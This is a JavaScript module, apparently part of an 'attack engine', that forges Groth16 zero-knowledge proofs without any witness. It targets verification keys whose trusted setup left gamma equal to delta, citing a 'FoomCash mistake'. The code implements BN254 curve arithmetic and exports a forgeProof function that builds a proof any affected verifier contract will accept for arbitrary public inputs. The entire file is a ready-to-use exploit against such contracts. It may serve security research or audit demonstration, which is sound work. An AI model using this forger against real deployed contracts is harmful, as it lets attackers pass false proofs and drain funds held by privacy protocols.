// Forge a Groth16 proof with NO witness, for a verification key whose trusted
// setup was left unfinished (gamma == delta). This is the FoomCash mistake: when
// gamma == delta, the pairing check accepts a = alpha, b = beta, c = -vk_x for
// ANY public inputs, because e(vk_x, gamma)*e(-vk_x, delta) = 1. No prover, no
// secret, no real Merkle path — the proof is made from the public key alone.
//
// Pure BN254 (alt_bn128) G1 arithmetic in bigint, so the attack engine needs no
// cryptography dependency beyond @stellar/stellar-sdk (used only for encoding).
import { g1Hex, g2Hex } from "./encoding.mjs";

const P = 21888242871839275222246405745257275088696311157297823662689037894645226208583n;
const mod = (a) => ((a % P) + P) % P;
const inv = (a) => {                 // Fermat: a^(P-2) mod P
  let base = mod(a), e = P - 2n, r = 1n;
  while (e > 0n) { if (e & 1n) r = (r * base) % P; base = (base * base) % P; e >>= 1n; }
  return r;
};
const toPt = (c) => [mod(BigInt(c[0])), mod(BigInt(c[1]))];   // affine [x, y] (z is 1 in vk JSON)
const add = (Pt, Q) => {
  if (!Pt) return Q;
  if (!Q) return Pt;
  const [x1, y1] = Pt, [x2, y2] = Q;
  if (x1 === x2 && mod(y1 + y2) === 0n) return null;          // P + (-P) = infinity
  const m = (x1 === x2 && y1 === y2)
    ? mod(mod(3n * x1 * x1) * inv(mod(2n * y1)))              // doubling (a = 0)
    : mod(mod(y2 - y1) * inv(mod(x2 - x1)));
  const x3 = mod(m * m - x1 - x2);
  return [x3, mod(m * (x1 - x3) - y1)];
};
const mul = (k, Pt) => {             // double-and-add
  let r = null, base = Pt, e = mod(k);
  while (e > 0n) { if (e & 1n) r = add(r, base); base = add(base, base); e >>= 1n; }
  return r;
};
const neg = (Pt) => Pt && [Pt[0], mod(-Pt[1])];

// vk + the exact public signals the contract will verify -> a forged { a, b, c }.
// publicSignals must have exactly vk.IC.length - 1 entries, each a field element.
export function forgeProof(vk, publicSignals) {
  if (!Array.isArray(vk.IC) || vk.IC.length < 2)
    throw new Error("verification key has no usable IC array");
  const n = vk.IC.length - 1;
  if (!Array.isArray(publicSignals) || publicSignals.length !== n)
    throw new Error(`this key expects ${n} public inputs, got ${publicSignals?.length}`);
  let vkx = toPt(vk.IC[0]);
  for (let i = 0; i < n; i++) vkx = add(vkx, mul(BigInt(publicSignals[i]), toPt(vk.IC[i + 1])));
  const c = neg(vkx);
  return { a: g1Hex(vk.vk_alpha_1), b: g2Hex(vk.vk_beta_2), c: g1Hex([c[0].toString(), c[1].toString()]) };
}
